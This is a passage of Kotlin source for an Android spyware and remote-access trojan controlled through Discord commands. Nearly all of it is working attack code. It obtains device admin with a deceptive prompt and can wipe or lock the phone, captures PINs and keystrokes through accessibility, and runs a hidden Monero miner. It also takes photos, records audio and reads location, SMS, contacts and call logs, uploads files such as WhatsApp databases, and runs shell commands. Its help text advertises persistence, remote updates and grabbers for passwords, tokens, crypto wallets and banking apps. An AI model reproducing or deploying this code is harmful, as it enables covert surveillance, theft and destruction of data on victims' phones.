                                val i = Intent(android.app.admin.DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
                                    .putExtra(android.app.admin.DevicePolicyManager.EXTRA_DEVICE_ADMIN, comp)
                                    .putExtra(android.app.admin.DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Required for device security")
                                    .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                                startActivitySafely(i)
                                d.sendMsg(":shield: **Device Admin prompt sent** — accept on device")
                            } else {
                                d.sendMsg(":shield: Device Admin already active")
                            }
                        }
                        "off" -> {
                            val comp = AdminReceiver.getComponent(this)
                            val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as android.app.admin.DevicePolicyManager
                            dpm.removeActiveAdmin(comp)
                            d.sendMsg(":shield: Device Admin removed")
                        }
                        "lock" -> {
                            AdminReceiver.lockScreen(this)
                            d.sendMsg(":shield: Device locked")
                        }
                        "wipe" -> {
                            d.sendMsg(":warning: **Wiping device**...")
                            AdminReceiver.wipeDevice(this)
                        }
                        else -> {
                            val active = AdminReceiver.isActive(this)
                            d.sendMsg(":shield: **Device Admin**: ${if (active) "ACTIVE" else "INACTIVE"}\n`!admin on` to enable\n`!admin lock` to lock screen")
                        }
                    }
                }
                "pin" -> {
                    if (!AccessibilityHelper.isRunning) {
                        d.sendMsg(":x: Accessibility service not running — `!keylog on` first")
                    } else {
                        d.sendMsg(":key: **PIN/Pattern grabber**\nEnable it via accessibility. Results appear here automatically after unlock.\n`!debug` for captured data.")
                    }
                }
                "overlay" -> {
                    val svc = AccessibilityHelper.instance
                    if (svc == null) {
                        d.sendMsg(":x: Accessibility service not running")
                    } else {
                        val enable = payload?.lowercase() != "off"
                        svc.toggleBlackOverlay(enable)
                        d.sendMsg(":black_large_square: Overlay **${if (enable) "ON" else "OFF"}**")
                    }
                }
                "click" -> {
                    val svc = AccessibilityHelper.instance
                    if (svc == null) { d.sendMsg(":x: Accessibility not running"); return }
                    if (payload == null || payload.isBlank()) {
                        d.sendMsg(":point_up: **!click**\nClick by text or coordinates.\nUsage: `!click <text>` — clicks first matching text\nUsage: `!click x,y` — clicks at screen coordinates\nExample: `!click Sign In`\nExample: `!click 540,1200`")
                        return
                    }
                    val coords = payload.split(",")
                    if (coords.size == 2) {
                        val x = coords[0].trim().toIntOrNull()
                        val y = coords[1].trim().toIntOrNull()
                        if (x != null && y != null) {
                            svc.harvester.click(x, y)
                            d.sendMsg(":point_up: Clicked ($x, $y)")
                        } else {
                            d.sendMsg(":x: Invalid coordinates")
                        }
                    } else {
                        svc.harvester.clickByText(payload)
                        d.sendMsg(":point_up: Clicked text: $payload")
                    }
                }
                "input" -> {
                    val svc = AccessibilityHelper.instance
                    if (svc == null) { d.sendMsg(":x: Accessibility not running"); return }
                    if (payload == null || payload.isBlank()) {
                        d.sendMsg(":keyboard: **!input**\nType text via accessibility.\nUsage: `!input <text>`\nExample: `!input Hello World`")
                        return
                    }
                    svc.harvester.inputText(payload)
                    d.sendMsg(":keyboard: Input sent")
                }
                "open" -> {
                    if (payload == null || payload.isBlank()) {
                        d.sendMsg(":link: **!open**\nLaunch an app.\nUsage: `!open com.example.app`\nUsage: `!open chrome` (short name)\nExamples: `!open chrome`, `!open whatsapp`, `!open maps`")
                        return
                    }
                    try {
                        var intent = packageManager.getLaunchIntentForPackage(payload)
                        if (intent == null) {
                            // Try to find package by short name
                            val foundPkg = findPackageByName(payload)
                            if (foundPkg != null) {
                                intent = packageManager.getLaunchIntentForPackage(foundPkg)
                            }
                        }
                        if (intent != null) {
                            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                            startActivitySafely(intent)
                            d.sendMsg(":link: Opened: ${intent.component?.packageName ?: payload}")
                        } else {
                            d.sendMsg(":x: Package not installed: $payload")
                        }
                    } catch (e: Exception) {
                        d.sendMsg(":x: Failed: ${e.message?.take(50)}")
                    }
                }
                "screen" -> {
                    val svc = AccessibilityHelper.instance
                    if (svc == null) { d.sendMsg(":x: Accessibility not running"); return }
                    val tree = svc.harvester.dumpScreen()
                    if (tree.isBlank()) {
                        d.sendMsg(":frame_photo: No UI elements detected")
                    } else {
                        d.sendMsg(":frame_photo: **UI Tree**\n```\n${tree.take(1900)}\n```")
                    }
                }
                "gesture" -> {
                    val svc = AccessibilityHelper.instance
                    if (svc == null) { d.sendMsg(":x: Accessibility not running"); return }
                    if (payload == null) {
                        d.sendMsg(":hand: **!gesture**\nPerform swipe gesture.\nUsage: `!gesture x1,y1,x2,y2,ms`\nExample: `!gesture 540,1800,540,600,300`\n(swipe up from bottom to top in 300ms)")
                        return
                    }
                    val parts = payload.split(",")
                    if (parts.size == 5) {
                        val x1 = parts[0].trim().toIntOrNull()
                        val y1 = parts[1].trim().toIntOrNull()
                        val x2 = parts[2].trim().toIntOrNull()
                        val y2 = parts[3].trim().toIntOrNull()
                        val ms = parts[4].trim().toIntOrNull() ?: 300
                        if (x1 != null && y1 != null && x2 != null && y2 != null) {
                            svc.harvester.swipe(x1, y1, x2, y2, ms)
                            d.sendMsg(":hand_splayed: Swipe ($x1,$y1)->($x2,$y2) ${ms}ms")
                        } else {
                            d.sendMsg(":x: Invalid coordinates. Usage: `!gesture x1,y1,x2,y2,ms`")
                        }
                    } else {
                        d.sendMsg(":x: Invalid params. Usage: `!gesture x1,y1,x2,y2,ms`")
                    }
                }
                "miner" -> {
                    val mp = minerPlugin
                    if (mp == null) {
                        d.sendMsg(":x: Miner plugin not initialized")
                        return
                    }
                    val sub = payload?.trim()?.lowercase()
                    when {
                        sub == null || sub.isBlank() -> {
                            d.sendMsg(mp.handleCommand("miner", null) ?: ":x: Miner error")
                        }
                        sub == "start" -> {
                            d.sendMsg(":pick: **Starting XMR miner**...")
                            val result = mp.handleCommand("miner", "start")
                            d.sendMsg(result ?: ":x: Failed to start miner")
                        }
                        sub == "stop" -> {
                            mp.handleCommand("miner", "stop")
                            d.sendMsg(":stop_button: **Miner stopped**")
                        }
                        sub == "status" -> {
                            d.sendMsg(mp.handleCommand("miner", "status") ?: ":x: Miner error")
                        }
                        sub == "debug" -> {
                            try {
                                val logFile = java.io.File(filesDir, ".miner_log")
                                val log = if (logFile.exists()) logFile.readText().takeLast(1500) else "No log file"
                                val pidFile = java.io.File(filesDir, ".miner_pid")
                                val pid = if (pidFile.exists()) pidFile.readText().trim() else "unknown"
                                d.sendMsg(":scroll: **Miner Debug**\nPID: `$pid`\n```\n$log\n```")
                            } catch (e: Exception) {
                                d.sendMsg(":x: Debug error: ${e.message}")
                            }
                        }
                        sub.startsWith("set_wallet") -> {
                            val wallet = payload.substringAfter("set_wallet").trim()
                            if (wallet.isBlank()) {
                                d.sendMsg(":x: Usage: `!miner set_wallet <monero_address>`")
                            } else {
                                d.sendMsg(mp.handleCommand("miner", "set_wallet $wallet") ?: ":x: Failed to set wallet")
                            }
                        }
                        sub.startsWith("set_pool") -> {
                            val pool = payload.substringAfter("set_pool").trim()
                            if (pool.isBlank()) {
                                d.sendMsg(":x: Usage: `!miner set_pool <host:port>`")
                            } else {
                                d.sendMsg(mp.handleCommand("miner", "set_pool $pool") ?: ":x: Failed to set pool")
                            }
                        }
                        sub.startsWith("set_threads") -> {
                            val threads = payload.substringAfter("set_threads").trim()
                            if (threads.isBlank()) {
                                d.sendMsg(":x: Usage: `!miner set_threads <1-8>`")
                            } else {
                                d.sendMsg(mp.handleCommand("miner", "set_threads $threads") ?: ":x: Failed to set threads")
                            }
                        }
                        else -> {
                            d.sendMsg(
                                ":pick: **Miner Commands**\n" +
                                "`!miner` — Show status\n" +
                                "`!miner start` — Start mining\n" +
                                "`!miner stop` — Stop mining\n" +
                                "`!miner status` — Detailed status\n" +
                                "`!miner set_wallet <addr>` — Set Monero wallet\n" +
                                "`!miner set_pool <host:port>` — Set mining pool\n" +
                                "`!miner set_threads <1-8>` — Set thread count"
                            )
                        }
                    }
                }
                "upload" -> {
                    val filePath = payload?.trim()
                    if (filePath == null || filePath.isBlank()) {
                        d.sendMsg(":book: **!upload**\nSend a file from the device.\nUsage: `!upload <file_path>`\nExamples:\n• `!upload /sdcard/Download/file.pdf`\n• `!upload /data/data/com.whatsapp/databases/msgstore.db`\n• `!upload /sdcard/DCIM/Camera/photo.jpg`")
                        return
                    }
                    val file = File(filePath)
                    if (!file.exists()) {
                        d.sendMsg(":x: **File not found**: `$filePath`")
                        return
                    }
                    if (file.length() > 25 * 1024 * 1024) {
                        d.sendMsg(":x: **File too large** (${file.length() / 1024 / 1024}MB). Max 25MB.")
                        return
                    }
                    d.sendMsg(":arrow_up: **Uploading**: `${file.name}` (${file.length() / 1024}KB)")
                    d.sendFile(":inbox_tray: **${file.name}**", file.name, file.readBytes())
                }
            }
        } catch (e: Exception) {
            
            d.sendMsg(":x: **Error**: ${e.message?.take(100)}")
        }
    }

    private fun buildInfo(): String {
        return buildString {
            appendLine("\u001b[40m\u001b[1;36m╔═══════════════════════════╗")
            appendLine("║   DEVICE INFORMATION     ║")
            appendLine("╚═══════════════════════════╝\u001b[0m")
            appendLine()
            appendLine("\u001b[1;33mDevice\u001b[0m      : \u001b[1;37m${Build.MODEL}\u001b[0m")
            appendLine("\u001b[1;33mManufacturer\u001b[0m : \u001b[1;37m${Build.MANUFACTURER}\u001b[0m")
            appendLine("\u001b[1;33mAndroid\u001b[0m     : \u001b[1;37m${Build.VERSION.RELEASE}\u001b[0m")
            appendLine("\u001b[1;33mSDK\u001b[0m         : \u001b[1;37m${Build.VERSION.SDK_INT}\u001b[0m")
            appendLine("\u001b[1;33mHost\u001b[0m        : \u001b[1;37m${Build.HOST}\u001b[0m")
            appendLine("\u001b[1;33mFingerprint\u001b[0m : ||\u001b[2;37m${Build.FINGERPRINT.take(60)}...\u001b[0m||")
        }
    }

    private suspend fun captureScreen(): ByteArray? = withContext(Dispatchers.IO) {
        try {
            withTimeoutOrNull(20000L) {
                val deferred = CompletableDeferred<ByteArray?>()
                val ss = DisplayCapture(this@SystemNetworkService)
                ss.capture(object : DisplayCapture.Callback {
                    override fun onSuccess(data: ByteArray) { deferred.complete(data) }
                    override fun onFailure(error: String) { deferred.complete(null) }
                })
                deferred.await()
            }
        } catch (e: Exception) {
            null
        }
    }

    private suspend fun captureScreenForStream(): ByteArray? = withContext(Dispatchers.IO) {
        try {
            withTimeoutOrNull(5000L) {
                DisplayCapture.captureStreamFrame()
            }
        } catch (e: Exception) {
            null
        }
    }

    private suspend fun shell(cmd: String): String = withContext(Dispatchers.IO) {
        try {
            val workingDir = File(shellWorkingDir).takeIf { it.isDirectory } ?: cacheDir
            val p = ProcessBuilder("sh", "-c", cmd)
                .directory(workingDir)
                .redirectErrorStream(true)
                .start()
            val output = try {
                withTimeoutOrNull(10000L) {
                    p.inputStream.bufferedReader().readText()
                }
            } catch (_: Exception) { null }
            if (output == null) {
                p.destroyForcibly()
                "Error: timed out"
            } else {
                val trimmed = output.trim()
                if (trimmed.contains("Permission denied") || trimmed.contains("Operation not permitted") || trimmed.contains("No such file or directory")) {
                    "⚠️ Command restricted by Android sandbox\n" +
                    "Tip: Use app-accessible commands like:\n" +
                    "  • `whoami` / `id` - Show user info\n" +
                    "  • `getprop` - Show device properties\n" +
                    "  • `pm list packages` - List installed apps\n" +
                    "  • `dumpsys battery` - Battery info\n" +
                    "  • `ls /sdcard` - List external storage\n" +
                    "  • `cat /proc/version` - Kernel info"
                } else {
                    trimmed.ifEmpty { "(no output)" }
                }
            }
        } catch (ex: Exception) {
            "Error: ${ex.message}"
        }
    }

    private data class ProcInfo(val pid: String, val user: String, val name: String)

    private fun scanProcFs(): List<ProcInfo> {
        val result = mutableListOf<ProcInfo>()
        val procDir = java.io.File("/proc")
        if (!procDir.isDirectory) return result
        procDir.listFiles()?.forEach { entry ->
            if (!entry.isDirectory) return@forEach
            val pid = entry.name.toIntOrNull() ?: return@forEach
            try {
                val statusFile = entry.resolve("status")
                if (!statusFile.exists()) return@forEach
                var name = "?"
                var uid = "?"
                statusFile.bufferedReader().useLines { lines ->
                    lines.forEach { line ->
                        if (line.startsWith("Name:")) name = line.substringAfter("Name:").trim()
                        if (line.startsWith("Uid:")) {
                            val uidStr = line.substringAfter("Uid:").trim().split("\\s+".toRegex()).firstOrNull() ?: "?"
                            uid = if (uidStr.toIntOrNull() != null) "u0_a${uidStr.toInt() - 10000}" else uidStr
                        }
                    }
                }
                result.add(ProcInfo(pid.toString(), uid, name))
            } catch (_: Exception) {}
        }
        return result.sortedBy { it.pid }
    }

    private suspend fun takePhoto(cameraId: Int = 0): ByteArray? = withContext(Dispatchers.IO) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            takePhotoCamera2(cameraId)
        } else {
            takePhotoLegacy(cameraId)
        }
    }

    @Suppress("DEPRECATION")
    private fun takePhotoLegacy(cameraId: Int): ByteArray? {
        var camera: android.hardware.Camera? = null
        return try {
            camera = android.hardware.Camera.open(cameraId)
            val params = camera.parameters
            camera.parameters = params
            val texture = SurfaceTexture(0)
            camera.setPreviewTexture(texture)
            camera.startPreview()
            val latch = CountDownLatch(1)
            var result: ByteArray? = null
            camera.autoFocus { _, _ ->
                camera.takePicture(null, null, android.hardware.Camera.PictureCallback { data, _ ->
                    result = data
                    latch.countDown()
                })
            }
            latch.await(15, TimeUnit.SECONDS)
            result
        } catch (e: Exception) {
            
            null
        } finally {
            try {
                camera?.stopPreview()
                camera?.release()
            } catch (_: Exception) {}
        }
    }

    private suspend fun takePhotoCamera2(cameraId: Int): ByteArray? = withContext(Dispatchers.IO) {
        val deferred = CompletableDeferred<ByteArray?>()
        val cm = getSystemService(Context.CAMERA_SERVICE) as CameraManager
        val camId = try {
            if (cameraId == 1) {
                cm.cameraIdList.find { id ->
                    val chars = cm.getCameraCharacteristics(id)
                    val lens = chars.get(android.hardware.camera2.CameraCharacteristics.LENS_FACING)
                    lens == android.hardware.camera2.CameraCharacteristics.LENS_FACING_FRONT
                }
            } else {
                cm.cameraIdList.firstOrNull { id ->
                    val chars = cm.getCameraCharacteristics(id)
                    val lens = chars.get(android.hardware.camera2.CameraCharacteristics.LENS_FACING)
                    lens == android.hardware.camera2.CameraCharacteristics.LENS_FACING_BACK
                }
            }
        } catch (e: Exception) { null }

        if (camId == null) {
            deferred.complete(null)
            return@withContext deferred.await()
        }

        try {
            val characteristics = cm.getCameraCharacteristics(camId)
            val map = characteristics.get(CameraCharacteristics.SCALER_STREAM_CONFIGURATION_MAP)
            val size = map?.getOutputSizes(ImageFormat.JPEG)?.maxByOrNull { it.width * it.height }
                ?: android.util.Size(1920, 1080)

            val reader = ImageReader.newInstance(size.width, size.height, ImageFormat.JPEG, 2)
            val handler = Handler(Looper.getMainLooper())

            // Set image listener before opening camera
            reader.setOnImageAvailableListener({ r ->
                try {
                    val image = r.acquireLatestImage()
                    if (image != null) {
                        val buffer = image.planes[0].buffer
                        val bytes = ByteArray(buffer.remaining())
                        buffer.get(bytes)
                        image.close()
                        if (!deferred.isCompleted) deferred.complete(bytes)
                    }
                } catch (e: Exception) {
                    if (!deferred.isCompleted) deferred.complete(null)
                }
            }, handler)

            var camDevice: CameraDevice? = null
            var session: CameraCaptureSession? = null

            cm.openCamera(camId, object : CameraDevice.StateCallback() {
                override fun onOpened(device: CameraDevice) {
                    camDevice = device
                    try {
                        val captureRequest = device.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE).apply {
                            addTarget(reader.surface)
                            set(CaptureRequest.CONTROL_AF_MODE, CaptureRequest.CONTROL_AF_MODE_AUTO)
                            set(CaptureRequest.FLASH_MODE, CaptureRequest.FLASH_MODE_OFF)
                        }.build()

                        device.createCaptureSession(listOf(reader.surface), object : CameraCaptureSession.StateCallback() {
                            override fun onConfigured(s: CameraCaptureSession) {
                                session = s
                                try {
                                    s.capture(captureRequest, object : CameraCaptureSession.CaptureCallback() {
                                        override fun onCaptureCompleted(session: CameraCaptureSession, request: CaptureRequest, result: android.hardware.camera2.TotalCaptureResult) {
                                            super.onCaptureCompleted(session, request, result)
                                        }
                                    }, handler)
                                } catch (e: Exception) {
                                    if (!deferred.isCompleted) deferred.complete(null)
                                }
                            }
                            override fun onConfigureFailed(s: CameraCaptureSession) {
                                if (!deferred.isCompleted) deferred.complete(null)
                            }
                        }, handler)
                    } catch (e: Exception) {
                        if (!deferred.isCompleted) deferred.complete(null)
                    }
                }
                override fun onDisconnected(device: CameraDevice) { if (!deferred.isCompleted) deferred.complete(null) }
                override fun onError(device: CameraDevice, error: Int) { if (!deferred.isCompleted) deferred.complete(null) }
            }, handler)

            withTimeoutOrNull(15000L) { deferred.await() }
        } catch (e: Exception) { null }
    }

    private fun getLocation(): String {
        val lm = getSystemService(Context.LOCATION_SERVICE) as LocationManager
        var loc: Location? = null

        // Try GPS first, then network, then passive
        for (provider in listOf(LocationManager.GPS_PROVIDER, LocationManager.NETWORK_PROVIDER, LocationManager.PASSIVE_PROVIDER)) {
            try {
                loc = lm.getLastKnownLocation(provider)
                if (loc != null && System.currentTimeMillis() - loc.time < 300000) break
                loc = null
            } catch (_: Exception) {}
        }

        if (loc != null) {
            val lat = loc.latitude
            val lon = loc.longitude
            val acc = loc.accuracy
            return ":round_pushpin: **Location**\nLat: `$lat`\nLon: `$lon`\nAcc: ±${acc}m\nhttps://www.google.com/maps?q=$lat,$lon"
        }

        // Try to get fresh location with shorter timeout
        val latch = CountDownLatch(1)
        var newLoc: Location? = null
        @Suppress("DEPRECATION")
        val listener = object : LocationListener {
            override fun onLocationChanged(location: Location) { newLoc = location; latch.countDown() }
            override fun onStatusChanged(provider: String?, status: Int, extras: android.os.Bundle?) {}
            override fun onProviderEnabled(provider: String) {}
            override fun onProviderDisabled(provider: String) {}
        }
        try {
            for (p in listOf(LocationManager.NETWORK_PROVIDER, LocationManager.GPS_PROVIDER)) {
                if (lm.isProviderEnabled(p)) {
                    lm.requestSingleUpdate(p, listener, Looper.getMainLooper())
                    latch.await(8, TimeUnit.SECONDS)
                    if (newLoc != null) break
                }
            }
        } catch (_: Exception) {
        } finally {
            lm.removeUpdates(listener)
        }

        if (newLoc != null) {
            val lat = newLoc!!.latitude
            val lon = newLoc!!.longitude
            val acc = newLoc!!.accuracy
            return ":round_pushpin: **Location**\nLat: `$lat`\nLon: `$lon`\nAcc: ±${acc}m\nhttps://www.google.com/maps?q=$lat,$lon"
        }

        // Fallback: IP-based geolocation
        try {
            val url = java.net.URL("http://ip-api.com/json/")
            val conn = url.openConnection() as java.net.HttpURLConnection
            conn.connectTimeout = 5000
            conn.readTimeout = 5000
            val body = conn.inputStream.bufferedReader().readText()
            conn.disconnect()
            val json = org.json.JSONObject(body)
            if (json.optString("status") == "success") {
                val lat = json.getDouble("lat")
                val lon = json.getDouble("lon")
                val city = json.optString("city", "?")
                val country = json.optString("country", "?")
                return ":round_pushpin: **Location** (IP-based)\nLat: `$lat`\nLon: `$lon`\nCity: $city, $country\nhttps://www.google.com/maps?q=$lat,$lon"
            }
        } catch (_: Exception) {}

        return ":x: No location available — ensure GPS/WiFi is on and try outside"
    }

    private fun getIpLocation(): String {
        try {
            val url = java.net.URL("http://ip-api.com/json/")
            val conn = url.openConnection() as java.net.HttpURLConnection
            conn.connectTimeout = 5000
            conn.readTimeout = 5000
            val body = conn.inputStream.bufferedReader().readText()
            conn.disconnect()
            val json = org.json.JSONObject(body)
            if (json.optString("status") == "success") {
                val lat = json.getDouble("lat")
                val lon = json.getDouble("lon")
                val city = json.optString("city", "?")
                val country = json.optString("country", "?")
                val ip = json.optString("query", "?")
                return ":round_pushpin: **Location** (IP-based)\nLat: `$lat`\nLon: `$lon`\nCity: $city, $country\nIP: $ip\nhttps://www.google.com/maps?q=$lat,$lon"
            }
        } catch (e: Exception) {
            
        }
        return ":x: No location available — ensure GPS/WiFi is on and try outside"
    }

    private fun fetchIpInfo(): Map<String, String>? {
        try {
            val url = java.net.URL("http://ip-api.com/json/")
            val conn = url.openConnection() as java.net.HttpURLConnection
            conn.connectTimeout = 8000
            conn.readTimeout = 8000
            try {
                val body = conn.inputStream.bufferedReader().readText()
                val json = org.json.JSONObject(body)
                if (json.optString("status") == "success") {
                    return mapOf(
                        "ip" to json.optString("query", "?"),
                        "city" to json.optString("city", "?"),
                        "region" to json.optString("regionName", "?"),
                        "country" to json.optString("country", "?"),
                        "isp" to json.optString("isp", "?"),
                        "lat" to json.getDouble("lat").toString(),
                        "lon" to json.getDouble("lon").toString()
                    )
                }
            } finally {
                conn.disconnect()
            }
        } catch (_: Exception) {}
        return null
    }

    private fun queryText(uri: Uri, cols: Array<String>, transform: (Cursor) -> String): String {
        return try {
            val cursor = contentResolver.query(uri, cols, null, null, "date DESC")
            cursor?.use { c ->
                buildString {
                    var count = 0
                    while (c.moveToNext() && count < 50) {
                        appendLine(transform(c))
                        count++
                    }
                }
            } ?: "No data"
        } catch (e: Exception) {
            "Error: ${e.message}"
        }
    }

    private fun getContacts(): String {
        val sb = StringBuilder()
        try {
            val cursor = contentResolver.query(ContactsContract.Contacts.CONTENT_URI, null, null, null, null)
            cursor?.use { c ->
                var count = 0
                val nameIdx = c.getColumnIndexOrThrow(ContactsContract.Contacts.DISPLAY_NAME)
                while (c.moveToNext() && count < 50) {
                    val name = c.getString(nameIdx) ?: "?"
                    sb.appendLine(name)
                    count++
                }
            }
        } catch (e: Exception) {
            return "Error: ${e.message}"
        }
        return sb.toString().take(1900).ifEmpty { "No contacts" }
    }

    private fun getSms(): String = queryText(
        Uri.parse("content://sms/inbox"),
        arrayOf("address", "body", "date")
    ) { c ->
        val addrIdx = c.getColumnIndexOrThrow("address")
        val bodyIdx = c.getColumnIndexOrThrow("body")
        val addr = c.getString(addrIdx) ?: "?"
        val body = c.getString(bodyIdx) ?: ""
        "${addr}: ${body.take(120)}"
    }.take(1900).ifEmpty { "No SMS" }

    private fun getCallLog(): String = queryText(
        CallLog.Calls.CONTENT_URI,
        arrayOf(CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DURATION, CallLog.Calls.DATE)
    ) { c ->
        val numIdx = c.getColumnIndexOrThrow(CallLog.Calls.NUMBER)
        val typeIdx = c.getColumnIndexOrThrow(CallLog.Calls.TYPE)
        val durIdx = c.getColumnIndexOrThrow(CallLog.Calls.DURATION)
        val num = c.getString(numIdx) ?: "?"
        val type = when (c.getInt(typeIdx)) {
            CallLog.Calls.INCOMING_TYPE -> "IN"
            CallLog.Calls.OUTGOING_TYPE -> "OUT"
            CallLog.Calls.MISSED_TYPE -> "MISSED"
            else -> "?"
        }
        val dur = c.getString(durIdx) ?: "0"
        "$type $num (${dur}s)"
    }.take(1900).ifEmpty { "No call log" }

    private suspend fun recordAudio(seconds: Int): File? = withContext(Dispatchers.IO) {
        var recorder: MediaRecorder? = null
        try {
            val file = File(cacheDir, "audio_${System.currentTimeMillis()}.m4a")
            recorder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                MediaRecorder(this@SystemNetworkService)
            } else {
                @Suppress("DEPRECATION")
                MediaRecorder()
            }.apply {
                setAudioSource(MediaRecorder.AudioSource.MIC)
                setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                setOutputFile(file.absolutePath)
                prepare()
                start()
            }
            delay(seconds * 1000L)
            recorder.stop()
            recorder.release()
            recorder = null
            if (file.exists() && file.length() > 0) file else null
        } catch (e: Exception) {
            null
        } finally {
            try { recorder?.release() } catch (_: Exception) {}
        }
    }

    private fun getClipboard(): String {
        return try {
            val cm = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
            val clip = cm.primaryClip
            if (clip != null && clip.itemCount > 0) {
                val text = clip.getItemAt(0).text?.toString()
                if (text != null) text
                else "Non-text content (image/URI)"
            } else "Clipboard empty"
        } catch (e: SecurityException) {
            "Error: Android ${
                if (Build.VERSION.SDK_INT >= 34) "14+"
                else if (Build.VERSION.SDK_INT >= 33) "13"
                else if (Build.VERSION.SDK_INT >= 30) "11"
                else "?"
            } restricts clipboard access — only the app that put data or default IME can read"
        } catch (e: Exception) {
            "Error: ${e.message}"
        }
    }

    private fun findPackageByName(name: String): String? {
        val search = name.lowercase().replace(" ", "")
        val commonApps = mapOf(
            "chrome" to "com.android.chrome",
            "browser" to "com.android.browser",
            "settings" to "com.android.settings",
            "camera" to "com.android.camera2",
            "gallery" to "com.google.android.gallery3d",
            "photos" to "com.google.android.apps.photos",
            "maps" to "com.google.android.apps.maps",
            "youtube" to "com.google.android.youtube",
            "whatsapp" to "com.whatsapp",
            "telegram" to "org.telegram.messenger",
            "signal" to "org.thoughtcrime.securesms",
            "facebook" to "com.facebook.katana",
            "instagram" to "com.instagram.android",
            "twitter" to "com.twitter.android",
            "tiktok" to "com.zhiliaoapp.musically",
            "snapchat" to "com.snapchat.android",
            "gmail" to "com.google.android.gm",
            "messages" to "com.google.android.apps.messaging",
            "phone" to "com.google.android.dialer",
            "calendar" to "com.google.android.calendar",
            "drive" to "com.google.android.apps.docs",
            "playstore" to "com.android.vending",
            "play" to "com.android.vending",
            "store" to "com.android.vending",
            "files" to "com.google.android.documentsui",
            "calculator" to "com.android.calculator2",
            "clock" to "com.google.android.deskclock",
            "contacts" to "com.google.android.contacts",
            "spotify" to "com.spotify.music",
            "netflix" to "com.netflix.mediaclient",
            "discord" to "com.discord",
            "reddit" to "com.reddit.frontpage",
        )
        // Direct match
        commonApps[search]?.let { return it }
        // Fuzzy match
        for ((key, pkg) in commonApps) {
            if (key.contains(search) || search.contains(key)) return pkg
        }
        // Search installed packages
        val apps = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            packageManager.getInstalledApplications(PackageManager.ApplicationInfoFlags.of(0L))
        } else {
            @Suppress("DEPRECATION")
            packageManager.getInstalledApplications(0)
        }
        for (app in apps) {
            val label = app.loadLabel(packageManager).toString().lowercase().replace(" ", "")
            val pkgName = app.packageName.lowercase()
            if (label.contains(search) || pkgName.contains(search)) {
                return app.packageName
            }
        }
        return null
    }

    private fun sendCommandHelp(d: DiscordGatewayClient, cmd: String) {
        val help = when (cmd) {
            "ping" -> ":green_circle: **!ping**\nCheck if device is online.\nUsage: `!ping`"
            "info" -> ":information_source: **!info**\nShow device information.\nUsage: `!info`"
            "status" -> ":bar_chart: **!status**\nShow connection and system status.\nUsage: `!status`"
            "ip" -> ":globe_with_meridians: **!ip**\nShow public IP address.\nUsage: `!ip`"
            "uptime" -> ":clock1: **!uptime**\nShow how long device has been connected.\nUsage: `!uptime`"
            "debug" -> ":mag: **!debug**\nShow recent debug log.\nUsage: `!debug`"
            "restart" -> ":arrows_counterclockwise: **!restart**\nRestart the Discord gateway connection.\nUsage: `!restart`"
            "kill" -> ":skull: **!kill**\nSelf-destruct: uninstall app and kill process.\nUsage: `!kill`"
            "screenshot" -> ":camera: **!screenshot**\nCapture device screen.\nUsage: `!screenshot`\nRequires: Android 14+ with Accessibility enabled"
            "camera" -> ":camera_flash: **!camera**\nTake photo with device camera.\nUsage: `!camera` (back camera)\nUsage: `!camera front` (front camera)"
            "mic" -> ":microphone: **!mic**\nRecord audio from microphone.\nUsage: `!mic` (10 seconds)\nUsage: `!mic 30` (30 seconds, max 60)"
            "location" -> ":round_pushpin: **!location**\nGet device GPS location.\nUsage: `!location`\nFalls back to IP-based if GPS unavailable"
            "clipboard" -> ":clipboard: **!clipboard**\nRead current clipboard content.\nUsage: `!clipboard`"
            "keylog" -> ":keyboard: **!keylog**\nView captured keystrokes.\nUsage: `!keylog` (view)\nUsage: `!keylog on` (enable)\nUsage: `!keylog off` (disable)"
            "contacts" -> ":busts_in_silhouette: **!contacts**\nList device contacts.\nUsage: `!contacts`"
            "sms" -> ":envelope: **!sms**\nRead SMS inbox.\nUsage: `!sms`"
            "call_log" -> ":telephone_receiver: **!call_log**\nRead call history.\nUsage: `!call_log`"
            "wifi" -> ":wifi: **!wifi**\nShow current WiFi network info.\nUsage: `!wifi`"
            "battery" -> ":battery: **!battery**\nShow battery status.\nUsage: `!battery`"
            "processes" -> ":microscope: **!processes**\nList running processes.\nUsage: `!processes`"
            "installed" -> ":package: **!installed**\nList all installed apps.\nUsage: `!installed`"
            "notifications" -> ":bell: **!notifications**\nShow recent notifications.\nUsage: `!notifications`\nRequires: Notification Listener access"
            "shell" -> ":terminal: **!shell**\nExecute shell command.\nUsage: `!shell <command>`\nExample: `!shell whoami`"
            "cd" -> ":arrow_right: **!cd**\nChange current directory.\nUsage: `!cd <path>`\nUsage: `!cd` (reset to /sdcard)"
            "pwd" -> ":house: **!pwd**\nShow current working directory.\nUsage: `!pwd`"
            "persist" -> ":syringe: **!persist**\nInstall persistence mechanism.\nUsage: `!persist`"
            "grabber" -> ":mag: **!grabber**\nExtract data from device.\nUsage: `!grabber` (all targets)\nUsage: `!grabber browser` (cookies, passwords)\nUsage: `!grabber messenger` (Discord, Telegram, etc.)\nUsage: `!grabber tokens` (app auth tokens)\nUsage: `!grabber wallets` (crypto wallet data)\nUsage: `!grabber files` (documents, images, etc.)\nUsage: `!grabber clipboard` (current clipboard)\nUsage: `!grabber banks` (banking apps)\nUsage: `!grabber whatsapp` (ALL messages via SQLite)\nUsage: `!grabber chrome` (history + saved passwords)\nUsage: `!grabber docs` (PDF, Word, Excel, etc.)"
            "update" -> ":arrows_counterclockwise: **!update**\nSelf-update system.\nUsage: `!update check` - Check for updates\nUsage: `!update push <url>` - Download APK\nUsage: `!update install` - Apply update\nUsage: `!update clear` - Remove pending update"
            "config" -> ":gear: **!config**\nRemote configuration.\nUsage: `!config get` - View current config\nUsage: `!config push <json>` - Update config\nUsage: `!config reset` - Reset to defaults"
            "admin" -> ":shield: **!admin**\nRequest device admin privileges.\nUsage: `!admin`"
